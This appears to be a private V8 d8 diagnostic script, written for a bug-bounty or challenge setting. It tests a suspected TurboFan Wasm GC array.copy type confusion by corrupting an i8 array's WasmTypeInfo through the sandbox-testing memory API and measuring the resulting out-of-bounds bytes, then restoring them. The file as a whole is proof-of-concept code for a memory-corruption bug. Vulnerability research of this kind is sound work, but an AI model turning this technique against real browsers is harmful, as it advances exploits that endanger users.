// Private, test-only diagnostic for the suspected JIT Wasm GC array.copy
// TypeInfo/layout mismatch. Run ONLY with an isolated x64 d8 built with
// v8_enable_memory_corruption_api=true, --sandbox-testing, and
// --allow-natives-syntax. This is not a standalone JS exploit and must never be
// sent to the public challenge Chrome.

d8.file.execute('pocs/lib/wasm-module-builder.js');
if (typeof Sandbox !== 'object' ||
    typeof Sandbox.corruptObjectField !== 'function') {
  throw new Error('requires sandbox-testing memory-corruption API d8');
}

const kHeapObjectTag = 1;
const kMapOffset = 0;
const kMapTypeInfoOffset = 0x14;
const kCanonicalElementTypeOffset = 0x8;
const memory = new DataView(new Sandbox.MemoryView(0, 0x100000000));
function ptr(obj) { return Sandbox.getAddressOf(obj) + kHeapObjectTag; }
function get32(address) {
  return memory.getUint32(address - kHeapObjectTag, true);
}
function set32(address, value) {
  memory.setUint32(address - kHeapObjectTag, value, true);
}

const builder = new WasmModuleBuilder();
const $u8arr = builder.addArray(kWasmI8, {mutability: true});
const $refarr = builder.addArray(kWasmExternRef, {mutability: true});
builder.addFunction('alloc_u8', makeSig([kWasmI32], [wasmRefType($u8arr)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $u8arr])
    .exportFunc();
builder.addFunction('alloc_ref', makeSig([kWasmI32], [wasmRefType($refarr)]))
    .addBody([kExprLocalGet, 0, kGCPrefix, kExprArrayNewDefault, $refarr])
    .exportFunc();
builder.addFunction(
    'copy_u8',
    makeSig([wasmRefType($u8arr), kWasmI32, wasmRefType($u8arr), kWasmI32,
             kWasmI32], []))
    .addBody([kExprLocalGet, 0, kExprLocalGet, 1, kExprLocalGet, 2,
              kExprLocalGet, 3, kExprLocalGet, 4, kGCPrefix, kExprArrayCopy,
              $u8arr, $u8arr])
    .exportFunc();

const instance = builder.instantiate();
const {alloc_u8, alloc_ref, copy_u8} = instance.exports;
print('TIERUP: request TurboFan for copy_u8 (Wasm function index 2)');
%WasmTierUpFunction(copy_u8);

// Arrange destination, live guard arrays, then source. Keep every object live.
const dst = alloc_u8(64);
const guards = [];
for (let i = 0; i < 24; ++i) guards.push(alloc_u8(64));
const src = alloc_u8(64);
const ref = alloc_ref(1);
const dst_raw = Sandbox.getAddressOf(dst);
const dst_size = Sandbox.getSizeOf(dst);
const src_raw = Sandbox.getAddressOf(src);
const src_size = Sandbox.getSizeOf(src);
const element_offset = 12;  // Raw object base to first i8 element on this x64 build.
for (let i = 0; i < 64; ++i) memory.setUint8(src_raw + element_offset + i, (0x41 + 17 * i) & 0xff);

print('LAYOUT dst=', dst_raw, 'dst_size=', dst_size,
      'guard0=', Sandbox.getAddressOf(guards[0]),
      'guard1=', Sandbox.getAddressOf(guards[1]),
      'src=', src_raw, 'src_size=', src_size);
print('CONTROL: uncorrupted i8 array.copy length=64');
copy_u8(dst, 0, src, 0, 64);
print('CONTROL_OK');

// Snapshot a bounded window immediately after the destination allocation. If
// the suspect helper copies 64 tagged slots into the one-byte-element array,
// this detects adjacent in-cage changes. The test restores the observed bytes
// and TypeInfo before further JS activity; this is disposable diagnostic state.
const monitor_start = dst_raw + dst_size;
const expected_overflow = 192;  // 64 * 4-byte tagged slots minus 64 i8 bytes.
const before = new Uint8Array(expected_overflow);
const expected = new Uint8Array(expected_overflow);
for (let i = 0; i < expected_overflow; ++i) {
  before[i] = memory.getUint8(monitor_start + i);
  // If the helper copies 256 bytes from src element 0, overflow byte i should
  // equal the byte at the same offset from the source element start.
  expected[i] = memory.getUint8(src_raw + element_offset + 64 + i);
}
// Derive the ref element encoding from a real ref array and corrupt only the
// shared i8 WasmTypeInfo. The Map's physical i8 stride is left intact.
const ref_map = get32(ptr(ref) + kMapOffset);
const ref_type_info = get32(ref_map + kMapTypeInfoOffset);
const ref_raw_element_type = get32(ref_type_info + kCanonicalElementTypeOffset);
const src_map = get32(ptr(src) + kMapOffset);
const src_type_info = get32(src_map + kMapTypeInfoOffset);
const old_element_type = get32(src_type_info + kCanonicalElementTypeOffset);
print('ABOUT_TO_CORRUPT: type=', old_element_type,
      '-> externref=', ref_raw_element_type,
      'physical stride byte=', memory.getUint8(src_map + 4));
set32(src_type_info + kCanonicalElementTypeOffset, ref_raw_element_type);

print('TRIGGER: TurboFan array.copy length 64 (> i8 inline threshold 20)');
copy_u8(dst, 0, src, 0, 64);
let changed = 0;
let matches_source_tail = 0;
let first = -1;
for (let i = 0; i < expected_overflow; ++i) {
  const after = memory.getUint8(monitor_start + i);
  if (after !== before[i]) {
    if (first < 0) first = i;
    ++changed;
  }
  if (after === expected[i]) ++matches_source_tail;
}
set32(src_type_info + kCanonicalElementTypeOffset, old_element_type);
for (let i = 0; i < expected_overflow; ++i) {
  memory.setUint8(monitor_start + i, before[i]);
}
print('OOB_OBSERVATION: changed=', changed, 'first=', first,
      'matching_source_tail=', matches_source_tail, '/', expected_overflow,
      'restored=true');
print('RETURNED_NORMALLY: no crash-filtered fault observed');